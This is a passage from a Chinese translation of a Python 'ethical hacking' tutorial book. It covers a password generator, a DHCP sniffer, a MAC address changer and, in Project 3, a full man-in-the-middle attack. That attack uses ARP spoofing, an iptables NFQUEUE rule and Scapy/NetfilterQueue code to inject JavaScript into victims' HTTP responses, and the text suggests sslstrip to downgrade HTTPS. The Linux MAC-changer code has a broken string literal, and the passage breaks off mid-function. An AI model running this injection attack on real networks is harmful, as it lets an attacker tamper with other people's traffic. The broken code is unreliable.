

# 使用Python进行实用的道德黑客攻击

托尼·斯内克所著书籍

## 关于作者

托尼·斯内克获得了美国大学计算机科学学士学位，以及美国大学工商管理学士学位。

他目前是韩国（釜山）国立海洋科技大学数据信息学系的博士候选人，邮编49112。

他的研究兴趣包括社交网络分析、大数据、人工智能和机器人技术。

他获得了第15届多媒体信息技术与应用国际会议（MITA 2019）的最佳论文奖。

## 目录

- 关于作者 1
- 目录 1
- 使用Python进行实用的道德黑客攻击 1
- 项目1：使用Python制作密码生成器 1
  - 导入模块 2
  - 设置参数解析器 2
  - 密码生成循环 4
  - 保存密码 6
  - 示例 6
  - 结论 9
- 项目2：使用Scapy在Python中制作DHCP监听器 10
  - 结论 12
- 项目3：在Python中向网络中的HTTP响应注入代码 13
  - 对目标进行ARP欺骗 17
  - 添加IPTables规则 18
  - 向HTTP数据包注入代码 18
  - 结论 19
- 项目4：使用Python制作MAC地址修改器 20
  - 在Linux上更改MAC地址 20
  - 在Windows上更改MAC地址 24
  - 结论 31
- 项目5：使用Python提取已保存的WiFi密码 32
  - 在Windows上获取Wi-Fi密码 32
  - 在Linux上获取Wi-Fi密码 34
  - 结论 37
- 项目6：使用Python提取Chrome浏览器Cookie 38
  - 结论 43
- 项目7：使用Python制作HTTP代理 44
  - 结论 49
- 项目8：在Python中使用Shodan API 49
  - 结论 55
- 项目9：使用Python提取Chrome浏览器密码 56
  - 删除密码 61
  - 结论 62
- 项目10：使用Python进行SYN洪泛攻击 63
  - 结论 66
- 项目11：使用Python构建SQL注入扫描器 67
  - 结论 72
- 项目12：使用Python破解PDF文件 73
  - 使用pikepdf破解PDF密码 73
  - 使用John The Ripper破解PDF密码 74
  - 使用iSeePassword Dr.PDF破解PDF密码 76
  - 结论 77
- 项目13：使用Python暴力破解ZIP文件密码 77
  - 结论 80
- 项目14：使用Scapy在Python中构建WiFi扫描器 80
  - 入门 81
  - 编写代码 82
  - 切换信道 85
  - 结论 86
- 想了解更多关于网络爬虫的知识？ 91
- 项目15：使用Python构建XSS漏洞扫描器 92
  - 执行Shell命令 99
  - 执行脚本 101
  - 结论 102
- 项目16：使用Python暴力破解SSH服务器 104
  - 免责声明 107
- 项目17：使用Python在图像中隐藏数据 108
  - 什么是隐写术？ 108
  - 什么是最低有效位？ 109
  - 入门 110
  - 将数据转换为二进制的便捷函数 110
  - 在图像中隐藏文本 111
  - 从图像中提取文本 112
  - 在图像中隐藏文件 114
  - 运行代码 120
  - 结论 123
- 项目18：使用Python制作子域名扫描器 124
- 项目19：使用Python提取所有网站链接 127
  - 想了解更多关于网络爬虫的知识？ 134
- 项目20：使用Python加密和解密文件 134
  - 生成密钥 135
  - 文本加密 136
  - 文件加密 138
  - 使用密码进行文件加密 140
  - 结论 146
- 项目21：使用Python创建反向Shell 147
  - 介绍 147
  - 服务器端 148
  - 客户端 150
  - 结果 153
  - 结论 154
- 项目22：使用Scapy在Python中嗅探网络中的HTTP数据包 154
- 项目23：使用Scapy在Python中断开设备与Wi-Fi的连接 159
- 项目24：使用Scapy在Python中进行DNS欺骗攻击 163
  - 什么是DNS 163
  - 什么是DNS欺骗 166
  - 编写脚本 170
  - 简单端口扫描器 184
  - 快速（多线程）端口扫描器 186
  - 结论 190
- 项目25：使用Python制作键盘记录器 192
  - 结论 200
- 项目26：使用Scapy在Python中检测ARP欺骗攻击 201
  - 编写脚本 201
- 项目27：使用Scapy在Python中构建ARP欺骗器 204
  - 什么是ARP欺骗 204
  - 编写Python脚本 206
- 项目28：使用Scapy在Python中制作网络扫描器 212
  - 总结 217

# 使用Python进行实用的道德黑客攻击

## 项目1：使用Python制作密码生成器

学习如何使用Python制作密码生成器，该生成器能够使用内置的`random`、`string`和`argparse`模块选择每种字符类型的长度。

密码生成器是允许用户根据偏好创建随机且自定义的强密码的工具。

在本教程中，我们将用Python制作一个用于生成密码的命令行工具。我们将使用`argparse`模块来更轻松地解析用户提供的命令行参数。让我们开始吧。

### 导入模块

让我们导入一些模块。对于这个程序，我们只需要从`argparse`导入`ArgumentParser`类，以及`random`和`secrets`模块。我们还需要`string`模块，它只包含一些字母和数字的集合。我们不需要安装其中任何一个，因为它们随Python一起提供：

```python
from argparse import ArgumentParser
import secrets
import random
import string
```

### 设置参数解析器

现在我们继续设置参数解析器。为此，我们将`ArgumentParser`类的一个新实例赋给我们的`parser`变量。我们给解析器一个名称和一个描述。如果用户在运行我们的程序时提供了`-h`参数，这些信息将会出现，它还会告诉他们可用的参数：

```python
### 设置参数解析器
parser = ArgumentParser(
    prog='Password Generator.',
    description='Generate any number of passwords with this tool.'
)
```

我们继续向解析器添加参数。前四个将是每种字符类型的数量：数字、小写字母、大写字母和特殊字符，我们还将这些参数的类型设置为`int`：

```python
# 向解析器添加参数
parser.add_argument("-n", "--numbers", default=0, help="Number of digits in the PW", type=int)
parser.add_argument("-l", "--lowercase", default=0, help="Number of lowercase chars in the PW", type=int)
parser.add_argument("-u", "--uppercase", default=0, help="Number of uppercase chars in the PW", type=int)
parser.add_argument("-s", "--special-chars", default=0, help="Number of special chars in the PW", type=int)
```

接下来，如果用户希望传递密码的总字符数，而不是指定每种字符类型的精确数量，那么`-t`或`--total-length`参数可以处理这个：

```python
# 添加总密码长度参数
parser.add_argument("-t", "--total-length", type=int,
                    help="The total password length. If passed, it will ignore -n, -l, -u and -s, "
                         "and generate completely random passwords with the specified length")
```

接下来的两个参数是存储密码的输出文件，以及要生成的密码数量。`amount`将是一个整数，输出文件是一个字符串（默认值）：

```python
# amount是一个数字，所以我们检查它是否为int类型。
parser.add_argument("-a", "--amount", default=1, type=int)
parser.add_argument("-o", "--output-file")
```

最后但同样重要的是，我们使用`ArgumentParser`类的`parse_args()`方法解析这些参数的命令行。如果我们不调用这个方法，解析器将不会检查任何内容，也不会引发任何异常：

```python
# 解析命令行参数。
args = parser.parse_args()
```

### 密码生成循环

我们继续程序的主要部分：密码生成循环。在这里，我们生成用户指定数量的密码。

我们需要定义`passwords`列表来保存所有生成的密码：

```python
# 密码列表
passwords = []
# 循环遍历密码数量。
for _ in range(args.amount):
```

在`for`循环中，我们首先检查是否传递了`total_length`。如果是，那么我们直接使用指定的长度生成随机密码：

```python
if args.total_length:
    # 使用基于所有可用字符的total_length长度
    # 生成随机密码
    passwords.append("".join(
        [secrets.choice(string.digits + string.ascii_letters + string.punctuation)
         for _ in range(args.total_length)]))
```

我们使用`secrets`模块而不是`random`，这样我们就可以生成密码学强度高的随机密码。

否则，我们创建一个`password`列表，它首先保存所有可能的字母，然后是密码字符串：

```python
else:
    password = []
```

现在我们将可能的字母、数字和特殊字符添加到 `password` 列表中。对于每种类型，我们检查它是否被传递给解析器。我们从 `string` 模块获取相应的字母：

```python
# If / how many numbers the password should contain
for _ in range(args.numbers):
    password.append(secrets.choice(string.digits))
```

```python
# If / how many uppercase characters the password should contain
for _ in range(args.uppercase):
    password.append(secrets.choice(string.ascii_uppercase))
```

```python
# If / how many lowercase characters the password should contain
for _ in range(args.lowercase):
    password.append(secrets.choice(string.ascii_lowercase))
```

```python
# If / how many special characters the password should contain
for _ in range(args.special_chars):
    password.append(secrets.choice(string.punctuation))
```

然后我们使用 `random.shuffle()` 函数来打乱列表。这是就地进行的：

```python
# Shuffle the list with all the possible letters, numbers and symbols.
random.shuffle(password)
```

之后，我们用空字符串 `""` 连接生成的字符，从而得到其字符串形式：

```python
# Get the letters of the string up to the length argument and then join them.
password = "".join(password)
```

最后但同样重要的是，我们将这个 `password` 追加到 `passwords` 列表中。

```python
# append this password to the overall list of password.
passwords.append(password)
```

再次提醒，如果你不确定 `random` 模块是如何工作的，请查看这个教程，它涵盖了如何使用该模块生成随机数据。

## 保存密码

在密码循环之后，我们检查用户是否指定了输出文件。如果是这样，我们只需打开文件（如果不存在则会创建）并写入密码列表：

```python
# Store the password to a .txt file.
if args.output_file:
    with open(args.output_file, 'w') as f:
        f.write('\n'.join(passwords))
```

在所有情况下，我们都会打印出密码。

```python
print('\n'.join(passwords))
```

## 示例

现在让我们使用这个脚本来生成不同的密码组合。首先，让我们打印帮助信息：

```
$ python password_generator.py --help
usage: Password Generator. [-h] [-n NUMBERS] [-l LOWERCASE] [-u UPPERCASE] [-s SPECIAL_CHARS] [-t TOTAL_LENGTH]
                           [-a AMOUNT] [-o OUTPUT_FILE]

Generate any number of passwords with this tool.

optional arguments:
  -h, --help            show this help message and exit
  -n NUMBERS, --numbers NUMBERS
                        Number of digits in the PW
  -l LOWERCASE, --lowercase LOWERCASE
                        Number of lowercase chars in the PW
  -u UPPERCASE, --uppercase UPPERCASE
                        Number of uppercase chars in the PW
  -s SPECIAL_CHARS, --special-chars SPECIAL_CHARS
                        Number of special chars in the PW
  -t TOTAL_LENGTH, --total-length TOTAL_LENGTH
                        The total password length. If passed, it will ignore -n, -l, -u and -s, and generate completely
                        random passwords with the specified length
  -a AMOUNT, --amount AMOUNT
  -o OUTPUT_FILE, --output-file OUTPUT_FILE
```

有很多内容要介绍，从 `--total-length` 或 `-t` 参数开始：

```
$ python password_generator.py --total-length 12
```

```
uQPxL'bkBV>#
```

这生成了一个长度为12的密码，包含所有可能的字符。好的，让我们生成10个这样的不同密码：

```
$ python password_generator.py --total-length 12 --amount 10
&8I-%5r>2&W&
k&DW<kC/obbr
=/'e-I?M&,Q!
YZF:Lt{*?m#.
VTJO%dKrb9w6
E7}D|IU}^{E~
b:|F%#iTxLsp
&Yswgw&|W*xp
$M`ui`&v92cA
G3e9fXb3u'lc
```

太棒了！让我们生成一个包含5个小写字母、2个大写字母、3个数字和1个特殊字符的密码，总共11个字符：

```
$ python password_generator.py -l 5 -u 2 -n 3 -s 1
1'n3GqxoiS3
```

好的，根据相同的规则生成5个不同的密码：

```
$ python password_generator.py -l 5 -u 2 -n 3 -s 1 -a 5
Xs7iM%x2ia2
ap6xTC0n3.c
]Rx2dDf78xx
c11=jozGsO5
Uxi^fG914gi
```

太好了！我们还可以生成6位数字的随机PIN码：

```
$ python password_generator.py -n 6 -a 5
743582
810063
627433
801039
118201
```

添加4个大写字母并保存到名为 `keys.txt` 的文件中：

```
$ python password_generator.py -n 6 -u 4 -a 5 --output-file keys.txt
75A7K66G2H
H33DPK1658
7443ROVD92
8U2HS2R922
T0Q2ET2842
```

当前工作目录中将出现一个新的 `keys.txt` 文件，其中包含这些密码，你可以生成任意数量的密码：

```
$ python password_generator.py -n 6 -u 4 -a 5000 --output-file keys.txt
```

## 结论

太棒了！你已经成功使用Python代码创建了一个密码生成器！看看你如何能为这个程序添加更多功能！

对于很长的列表，你可能不想将结果打印到控制台，因此你可以省略代码中将生成的密码打印到控制台的最后一行。

# 项目2：使用Scapy在Python中制作DHCP监听器

学习如何使用Python中的Scapy库通过嗅探网络中的DHCP数据包来制作DHCP监听器。

[动态主机配置协议（DHCP）](https://en.wikipedia.org/wiki/Dynamic_Host_Configuration_Protocol)是一种网络协议，它为连接到网络的客户端提供从DHCP服务器获取TCP/IP配置信息（如私有IP地址）的能力。

DHCP服务器（可以是接入点、路由器或在服务器中配置）动态地为连接到网络的每个设备分配IP地址和其他配置参数。

DHCP协议使用[用户数据报协议（UDP）](https://en.wikipedia.org/wiki/User_Datagram_Protocol)来执行服务器和客户端之间的通信。它通过两个端口号实现：服务器使用UDP端口号67，客户端使用UDP端口号68。

在本教程中，我们将使用Python中的Scapy库制作一个简单的DHCP监听器。换句话说，我们将能够监听网络中的DHCP数据包，并在设备连接到我们所在的网络时提取有价值的信息。

首先，让我们安装Scapy：

```
$ pip install scapy
```

如果你在安装Scapy时遇到问题，我建议你按照[这个教程](this tutorial)操作，如果你在Ubuntu或其他类似发行版或Windows 10上，请参考[这里](here)。

你可能已经知道，Scapy中的 `sniff()` 函数负责嗅探任何可以被监控的数据包类型。幸运的是，为了过滤掉我们不感兴趣的其他数据包，我们只需在 `sniff()` 函数中使用过滤器参数：

```python
from scapy.all import *
import time

def listen_dhcp():
    # Make sure it is DHCP with the filter options
    sniff(prn=print_packet, filter='udp and (port 67 or port 68)')
```

在 `listen_dhcp()` 函数中，我们传递了 `print_packet()` 函数，该函数将被定义为每当一个数据包被嗅探并匹配过滤器时执行的回调函数。

为了过滤DHCP，我们匹配属性中端口为67或68的UDP数据包。

让我们定义 `print_packet()` 函数：

```python
def print_packet(packet):
    # initialize these variables to None at first
    target_mac, requested_ip, hostname, vendor_id = [None] * 4
    # get the MAC address of the requester
    if packet.haslayer(Ether):
        target_mac = packet.getlayer(Ether).src
```

```python
# get the DHCP options
dhcp_options = packet[DHCP].options
for item in dhcp_options:
    try:
        label, value = item
    except ValueError:
        continue
    if label == 'requested_addr':
        # get the requested IP
        requested_ip = value
    elif label == 'hostname':
        # get the hostname of the device
        hostname = value.decode()
    elif label == 'vendor_class_id':
        # get the vendor ID
        vendor_id = value.decode()
if target_mac and vendor_id and hostname and requested_ip:
    # if all variables are not None, print the device details
    time_now = time.strftime("[%Y-%m-%d - %H:%M:%S]")
    print(f"{time_now} : {target_mac} - {hostname} / {vendor_id} requested {requested_ip}")
```

首先，我们从 `Ether` 数据包层的 `src` 属性中提取MAC地址。

其次，如果数据包中包含DHCP选项，我们遍历它们并提取 `requested_addr`（即请求的IP地址）、`hostname`（请求者的主机名）和 `vendor_class_id`（DHCP供应商客户端ID）。之后，我们获取当前时间并打印详细信息。让我们开始嗅探：

if __name__ == "__main__":
    listen_dhcp()

在运行脚本之前，请确保你已连接到自己的网络进行测试，然后使用另一台设备连接到该网络并查看输出。以下是我尝试连接三台不同设备时的结果：

```
[2022-04-05 - 09:42:07] : d8:12:65:be:88:af - DESKTOP-PSU2DCJ / MSFT 5.0 requested 192.168.43.124
[2022-04-05 - 09:42:24] : 1c:b7:96:ab:ec:f0 - HUAWEI_P30-9e8b07efe8a355 / HUAWEI:android:ELE requested 192.168.43.4
[2022-04-05 - 09:58:29] : 48:13:7e:fe:a5:e3 - android-a5c29949fa129cde / dhcpcd-5.5.6 requested 192.168.43.66
```

## 结论

太棒了！现在你有了一个用Python编写的快速DHCP监听器，你可以扩展它。我建议你在`print_packet()`函数中打印`dhcp_options`变量，看看那个对象是什么样子的。

# 项目3：在Python中向网络中的HTTP响应注入代码

学习如何使用Python中的Scapy和NetfilterQueue，在伪造的网络中向HTTP响应数据包注入Javascript、HTML或CSS。

在对网络中的目标计算机执行ARP欺骗后，你可以进行多种类型的攻击。正如你可能已经知道的，当你在网络上对目标进行ARP欺骗时，你将成为中间人，这意味着传输的每一个数据包都会被攻击者看到并可能被修改。

在本教程中，你将学习如何使用Python中的Scapy库，向网络中的HTTP数据包注入Javascript（甚至HTML和CSS）代码。

[Scapy](https://scapy.net/)是一个用Python编写的计算机网络数据包操作工具。它原生运行在Linux上，为我们提供了轻松嗅探、读取和修改数据包的能力。

要能够实时修改数据包，你必须：

- 拥有一台Linux机器，Kali Linux是加分项。
- 通过ARP欺骗目标成为中间人，[ARP欺骗教程](https://www.hackingarticles.in/arp-spoofing-with-ettercap/)将提供更多关于如何操作的细节，我们将在本教程中直接运行脚本。
- 在[iptables](https://linux.die.net/man/8/iptables)命令上添加一个新的NFQUEUE FORWARD规则。
- 运行本教程的Python脚本。

首先，让我们安装本教程所需的库：

```
$ pip install scapy==2.4.5 netfilterqueue colorama
```

[NetfilterQueue](https://github.com/kti/python-netfilterqueue)提供了对Linux上iptables规则匹配的数据包的访问。因此，数据包可以被修改、丢弃、接受或重新排序。

我们将[使用colorama来彩色打印](https://pypi.org/project/colorama/)。

首先，让我们导入库并初始化颜色：

```
from scapy.all import *
from colorama import init, Fore
import netfilterqueue
import re

# initialize colorama
init()

# define colors
GREEN = Fore.GREEN
RESET = Fore.RESET
```

接下来，要绑定到NetfilterQueue，我们需要创建一个接受数据包作为参数的函数，并在那里进行数据包修改。这个函数会很长，因此分为两部分：

```
def process_packet(packet):
    """
    This function is executed whenever a packet is sniffed
    """
    # convert the netfilterqueue packet into Scapy packet
    spacket = IP(packet.get_payload())
    if spacket.haslayer(Raw) and spacket.haslayer(TCP):
        if spacket[TCP].dport == 80:
            # HTTP request
            print(f"[*] Detected HTTP Request from {spacket[IP].src} to {spacket[IP].dst}")
            try:
                load = spacket[Raw].load.decode()
            except Exception as e:
                # raw data cannot be decoded, apparently not HTML
                # forward the packet exit the function
                packet.accept()
                return
            # remove Accept-Encoding header from the HTTP request
            new_load = re.sub(r"Accept-Encoding:.*\r\n", "", load)
            # set the new data
            spacket[Raw].load = new_load
            # set IP length header, checksums of IP and TCP to None
            # so Scapy will re-calculate them automatically
            spacket[IP].len = None
            spacket[IP].chksum = None
            spacket[TCP].chksum = None
            # set the modified Scapy packet back to the netfilterqueue packet
            packet.set_payload(bytes(spacket))
```

这只是函数的一半：

- 我们通过将`packet.get_payload()`包装在`IP()`数据包中，将Netfilterqueue数据包转换为Scapy数据包。
- 如果数据包是`Raw`层（某种数据）且具有TCP层，并且目标端口是80，那么它肯定是一个HTTP请求。
- 在HTTP请求中，我们查找`Accept-Encoding`头，如果存在，我们就简单地移除它，这样我们就能获得原始HTML代码的HTTP响应，而不是某种压缩格式如gzip。
- 我们还将IP数据包的长度、TCP和IP层的校验和设置为`None`，这样Scapy会自动重新计算它们。

接下来，这是检测HTTP响应的另一部分：

```
        if spacket[TCP].sport == 80:
            # HTTP response
            print(f"[*] Detected HTTP Response from {spacket[IP].src} to {spacket[IP].dst}")
            try:
                load = spacket[Raw].load.decode()
            except:
                packet.accept()
                return
            # if you want to debug and see the HTML data
            # print("Load:", load)
            # Javascript code to add, feel free to add any Javascript code
            added_text = "<script>alert('Javascript Injected successfully!');</script>"
            # or you can add HTML as well!
            # added_text = "<p><b>HTML Injected successfully!</b></p>"
            # calculate the length in bytes, each character corresponds to a byte
            added_text_length = len(added_text)
            # replace the </body> tag with the added text plus </body>
            load = load.replace("</body>", added_text + "</body>")
            if "Content-Length" in load:
                # if Content-Length header is available
                # get the old Content-Length value
                content_length = int(re.search(r"Content-Length: (\d+)\r\n", load).group(1))
                # re-calculate the content length by adding the length of the injected code
                new_content_length = content_length + added_text_length
                # replace the new content length to the header
                load = re.sub(r"Content-Length:.*\r\n", f"Content-Length: {new_content_length}\r\n", load)
                # print a message if injected
                if added_text in load:
                    print(f"{GREEN}[+] Successfully injected code to {spacket[IP].dst}{RESET}")
            # if you want to debug and see the modified HTML data
            # print("Load:", load)
            # set the new data
            spacket[Raw].load = load
            # set IP length header, checksums of IP and TCP to None
            # so Scapy will re-calculate them automatically
            spacket[IP].len = None
            spacket[IP].chksum = None
            spacket[TCP].chksum = None
            # set the modified Scapy packet back to the netfilterqueue packet
            packet.set_payload(bytes(spacket))
    # accept all the packets
    packet.accept()
```

现在，如果源端口是80，那么它就是一个HTTP响应，这正是我们应该修改数据包的地方：

- 首先，我们从数据包的`load`属性中提取HTTP响应中的HTML内容。
- 其次，由于每个HTML代码都有闭合的body标签（`</body>`），我们可以简单地将其替换为注入的代码（如JS），并在末尾追加`</body>`。
- 在修改了`load`变量之后，我们需要重新计算HTTP响应中发送的`Content-Length`头，我们将注入代码的长度加到原始长度上，并使用`re.sub()`函数设置回去。如果文本在load中，我们会打印一条绿色消息，表明我们已成功修改了HTTP响应的HTML。
- 此外，我们像之前一样设置`load`并移除长度和校验和，这样Scapy会重新计算它们。
- 最后，我们将修改后的Scapy数据包设置到NetfilterQueue数据包中，并接受所有转发的数据包。

现在我们的函数准备好了，让我们运行队列：

```
if __name__ == "__main__":
    # initialize the queue
    queue = netfilterqueue.NetfilterQueue()
    # bind the queue number 0 to the process_packet() function
    queue.bind(0, process_packet)
    # start the filter queue
    queue.run()
```

实例化`NetfilterQueue()`之后，我们将之前定义的函数绑定到队列号0，然后运行队列。

请将文件保存为`http_code_injector.py`，让我们发起攻击。

## 对目标进行ARP欺骗

要开始，你需要有两台连接到同一网络的机器。目标机器可以是任何操作系统。然而，攻击者机器需要是Linux。否则，这将无法工作。

一旦你有了目标机器的IP地址以及网关（路由器或接入点）IP地址，获取[这个ARP欺骗Python脚本](this ARP Spoofing Python script)并在攻击者机器上运行它：

```
$ python3 arp_spoof.py 192.168.43.112 192.168.43.1
```

在我的案例中，192.168.43.112是目标机器的IP地址，网关IP是192.168.43.1；输出将如下所示：

```
[!] Enabling IP Routing...
[!] IP Routing enabled.
```

这启用了IP转发，这对于在攻击者机器上转发数据包是必要的。如果你想查看此脚本发送的ARP数据包，只需传递`-v`或`--verbose`参数。

## 添加IPTables规则

既然你已经处于中间人位置，现在就在iptables上添加`FORWARD`规则：

```
$ iptables -I FORWARD -j NFQUEUE --queue-num 0
```

运行此命令后，你会发现目标机器会失去互联网连接，这是因为数据包被卡在了攻击者的机器上，我们需要运行脚本来恢复连接。

## 向HTTP数据包注入代码

现在我们只需运行本教程的Python代码：

```
$ python http_code_injector.py
```

然后在目标机器上浏览任意HTTP网站，例如[ptsv2.com](http://ptsv2.com)或[http://httpbin.org](http://httpbin.org)，你会在攻击者的机器上看到类似这样的输出：

```
[*] Detected HTTP Response from 216.239.38.21 to 192.168.43.112
[*] Detected HTTP Response from 216.239.38.21 to 192.168.43.112
[*] Detected HTTP Response from 216.239.38.21 to 192.168.43.112
[*] Detected HTTP Response from 216.239.38.21 to 192.168.43.112
[*] Detected HTTP Response from 216.239.38.21 to 192.168.43.112
[+] Successfully injected code to 192.168.43.112
[*] Detected HTTP Response from 216.239.38.21 to 192.168.43.112
[*] Detected HTTP Response from 216.239.38.21 to 192.168.43.112
[*] Detected HTTP Response from 216.239.38.21 to 192.168.43.112
[*] Detected HTTP Response from 216.239.38.21 to 192.168.43.112
```

在目标机器的浏览器上，你会看到我们注入的警报：

![](img/ce56e3401d1cf59e9d69052094d3d98b_24_0.png)

如果你查看页面源代码，也会看到注入的代码：

```
html
108 document.getElementById("randomToilet").onclick = function() {
109 
110 var randStr = Array(5+1).join((Math.random().toString(36)+'0000000000000000').slice(2, 18)).slice(0, 5);
111 var timestr = Math.round((new Date()).getTime() / 1000);
112 var final = randStr + "-" + timestr
113 
114 location.href = "/t/" + final;
115 }
116 </script>
117 
118 </div>
119 </div>
120 </div>
121 
122 
123 </div>
124 </div>
125 <script>alert('Javascript Injected successfully!');</script></body> <---
126 </html>
127
```

## 结论

太棒了！现在你不再局限于这些！你可以注入HTML、CSS、替换标题、替换样式、替换图片等等；限制只在于你的想象力。

完成攻击后，请确保按CTRL+C停止ARP欺骗脚本，并运行`iptables --flush`命令将一切恢复正常。

请注意，此代码仅适用于HTTP网站。如果你想让它在HTTPS上工作，可以考虑使用[sslstrip](https://github.com/moxie0/sslstrip)等工具将目标机器从HTTPS降级为HTTP。

> > 请注意，我们不对您使用此代码造成的任何损害负责，请在您自己的机器上使用或获得许可后用于学习目的。

## 项目4：用Python制作MAC地址修改器

学习如何在Windows和Linux中使用Python的subprocess模块制作MAC地址修改器。

[MAC地址](https://en.wikipedia.org/wiki/MAC_address)是分配给连接到网络的任何设备中每个网络接口的唯一标识符。更改此地址有许多好处，包括防止MAC地址封锁；如果您的MAC地址在接入点上被封锁，只需更改它即可继续使用该网络。

在本教程中，您将学习如何在Windows和Linux环境中使用Python更改MAC地址。

我们无需安装任何东西，因为我们将使用Python中的[subprocess](https://docs.python.org/3/library/subprocess.html)模块与Linux上的`ifconfig`命令以及Windows上的`getmac`、`reg`和`wmic`命令进行交互。

## 在Linux上更改MAC地址

首先，打开一个新的Python文件并导入库：

```
import subprocess
import string
import random
import re
```

我们将可以选择随机生成新的MAC地址或更改为指定的地址。因此，让我们创建一个函数来生成并返回MAC地址：

```
def get_random_mac_address():
    """Generate and return a MAC address in the format of Linux"""
    # get the hexdigits uppercased
    uppercased_hexdigits = ".join(set(string.hexdigits.upper()))
    # 2nd character must be 0, 2, 4, 6, 8, A, C, or E
    mac = ""
    for i in range(6):
        for j in range(2):
            if i == 0:
                mac += random.choice("02468ACE")
            else:
                mac += random.choice(uppercased_hexdigits)
        mac += ":"
    return mac.strip(":")
```

我们使用string模块获取MAC地址中使用的十六进制数字；我们移除小写字符，并使用random模块从这些字符中采样。

接下来，让我们创建另一个函数，使用ifconfig命令获取我们机器的当前MAC地址：

```
def get_current_mac_address(iface):
    # use the ifconfig command to get the interface details, including the MAC address
    output = subprocess.check_output(f"ifconfig {iface}", shell=True).decode()
    return re.search("ether (.+) ", output).group().split()[1].strip()
```

我们使用`subprocess`模块中的`check_output()`函数，该函数在默认shell上运行命令并返回命令输出。

MAC地址位于`"ether"`单词之后，我们使用`re.search()`方法来获取它。

现在我们有了工具，让我们创建更改MAC地址的核心函数：

```
def change_mac_address(iface, new_mac_address):
    # disable the network interface
    subprocess.check_output(f"ifconfig {iface} down", shell=True)
    # change the MAC
    subprocess.check_output(f"ifconfig {iface} hw ether {new_mac_address}", shell=True)
    # enable the network interface again
    subprocess.check_output(f"ifconfig {iface} up", shell=True)
```

非常简单，`change_mac_address()`函数接受接口和新MAC地址作为参数，它禁用接口，更改MAC地址，然后再次启用它。

现在我们有了所有内容，让我们使用`argparse`模块来包装我们的脚本：

```
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="Python Mac Changer on Linux")
    parser.add_argument("interface", help="The network interface name on Linux")
    parser.add_argument("-r", "--random", action="store_true", help="Whether to generate a random MAC address")
    parser.add_argument("-m", "--mac", help="The new MAC you want to change to")
    args = parser.parse_args()
    iface = args.interface
    if args.random:
        # if random parameter is set, generate a random MAC
        new_mac_address = get_random_mac_address()
    elif args.mac:
        # if mac is set, use it instead
        new_mac_address = args.mac
    # get the current MAC address
    old_mac_address = get_current_mac_address(iface)
    print("[*] Old MAC address:", old_mac_address)
    # change the MAC address
    change_mac_address(iface, new_mac_address)
    # check if it's really changed
    new_mac_address = get_current_mac_address(iface)
    print("[+] New MAC address:", new_mac_address)
```

我们总共有三个参数要传递给此脚本：

- `interface`：您要更改MAC地址的网络接口名称，您可以使用Linux中的`ifconfig`或`ip`命令获取它。
- `-r`或`--random`：是否生成随机MAC地址而不是指定的地址。
- `-m`或`--mac`：我们想要更改到的新MAC地址，不要与`-r`参数一起使用。

在主代码中，我们使用`get_current_mac_address()`函数获取旧MAC地址，更改MAC地址，然后再次运行`get_current_mac_address()`以检查是否已更改。以下是运行示例：

```
$ python mac_address_changer_linux.py wlan0 -r
```

我的接口名称是`wlan0`，我选择了`-r`来随机生成MAC地址。输出如下：

```
[*] Old MAC address: 84:76:04:07:40:59
[+] New MAC address: ee:52:93:6e:1c:f2
```

现在让我们更改为指定的MAC地址：

```
$ python mac_address_changer_linux.py wlan0 -m 00:FA:CE:DE:AD:00
```

输出：

```
[*] Old MAC address: ee:52:93:6e:1c:f2
[+] New MAC address: 00:fa:ce:de:ad:00
```

更改会反映在机器上以及同一网络和路由器中的其他机器上。

## 在Windows上更改MAC地址

在Windows上，我们将使用三个主要命令，它们是：

- `getmac`：此命令返回网络接口列表及其MAC地址和传输名称；当接口未连接时，后者不会显示。

## Windows MAC 地址更改工具

`reg`：这是用于与 Windows 注册表交互的命令。我们可以使用 `winreg` 模块来实现相同的目的。不过，我更喜欢使用 `reg` 命令。

`wmic`：我们将使用此命令来禁用和启用网络适配器，以便 MAC 地址的更改能够生效。

让我们开始：

```python
import subprocess
import regex as re
import string
import random

# 网络接口的注册表路径
network_interface_reg_path = r"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Class\{4d36e972-e325-11ce-bfc1-08002be10318}"
# 传输名称的正则表达式，格式类似 {AF1B45DB-B5D4-46D0-B4EA-3E18FA49BF5F}
transport_name_regex = re.compile("{.+}")
# MAC 地址的正则表达式
mac_address_regex = re.compile(r"([A-Z0-9]{2}[:-]){5}([A-Z0-9]{2})")
```

`network_interface_reg_path` 是注册表中存储网络接口详细信息的路径。我们使用 `transport_name_regex` 和 `mac_address_regex` 正则表达式，分别从 `getmac` 命令的输出中提取每个已连接适配器的传输名称和 MAC 地址。

接下来，让我们创建两个简单的函数：一个用于生成随机 MAC 地址（与之前类似，但采用 Windows 格式），另一个用于在用户指定 MAC 地址时进行清理：

```python
def get_random_mac_address():
    """生成并返回一个 Windows 格式的 MAC 地址"""
    # 获取大写的十六进制字符
    uppercased_hexdigits = "".join(set(string.hexdigits.upper()))
    # 第二个字符必须是 2、4、A 或 E
    return random.choice(uppercased_hexdigits) + random.choice("24AE") + "".join(random.sample(uppercased_hexdigits, k=10))
```

```python
def clean_mac(mac):
    """一个简单的函数，用于清理 MAC 地址中的非十六进制字符

    主要用于移除 MAC 地址中的 '-' 和 ':' 并将其转换为大写"""
    return "".join(c for c in mac if c in string.hexdigits).upper()
```

出于某种原因，在 Windows 10 上，MAC 地址的第二个字符只能是 2、4、A 和 E。我尝试过其他偶数字符，但都没有成功。

下面是负责获取可用适配器 MAC 地址的函数：

```python
def get_connected_adapters_mac_address():
    # 创建一个列表，用于收集已连接适配器的 MAC 地址及其传输名称
    connected_adapters_mac = []
    # 使用 getmac 命令提取信息
    for potential_mac in subprocess.check_output("getmac").decode().splitlines():
        # 从行中解析 MAC 地址
        mac_address = mac_address_regex.search(potential_mac)
        # 从行中解析传输名称
        transport_name = transport_name_regex.search(potential_mac)
        if mac_address and transport_name:
            # 如果找到了 MAC 地址和传输名称，则将它们添加到列表中
            connected_adapters_mac.append((mac_address.group(), transport_name.group()))
    return connected_adapters_mac
```

它使用 Windows 上的 `getmac` 命令，并返回一个包含 MAC 地址及其传输名称的列表。

当上述函数返回多个适配器时，我们需要提示用户选择要更改 MAC 地址的适配器。下面的函数实现了这一功能：

```python
def get_user_adapter_choice(connected_adapters_mac):
    # 打印可用的适配器
    for i, option in enumerate(connected_adapters_mac):
        print(f"#{i}: {option[0]}, {option[1]}")
    if len(connected_adapters_mac) <= 1:
        # 当只有一个适配器时，直接选择它
        return connected_adapters_mac[0]
    # 提示用户选择一个网络适配器索引
    try:
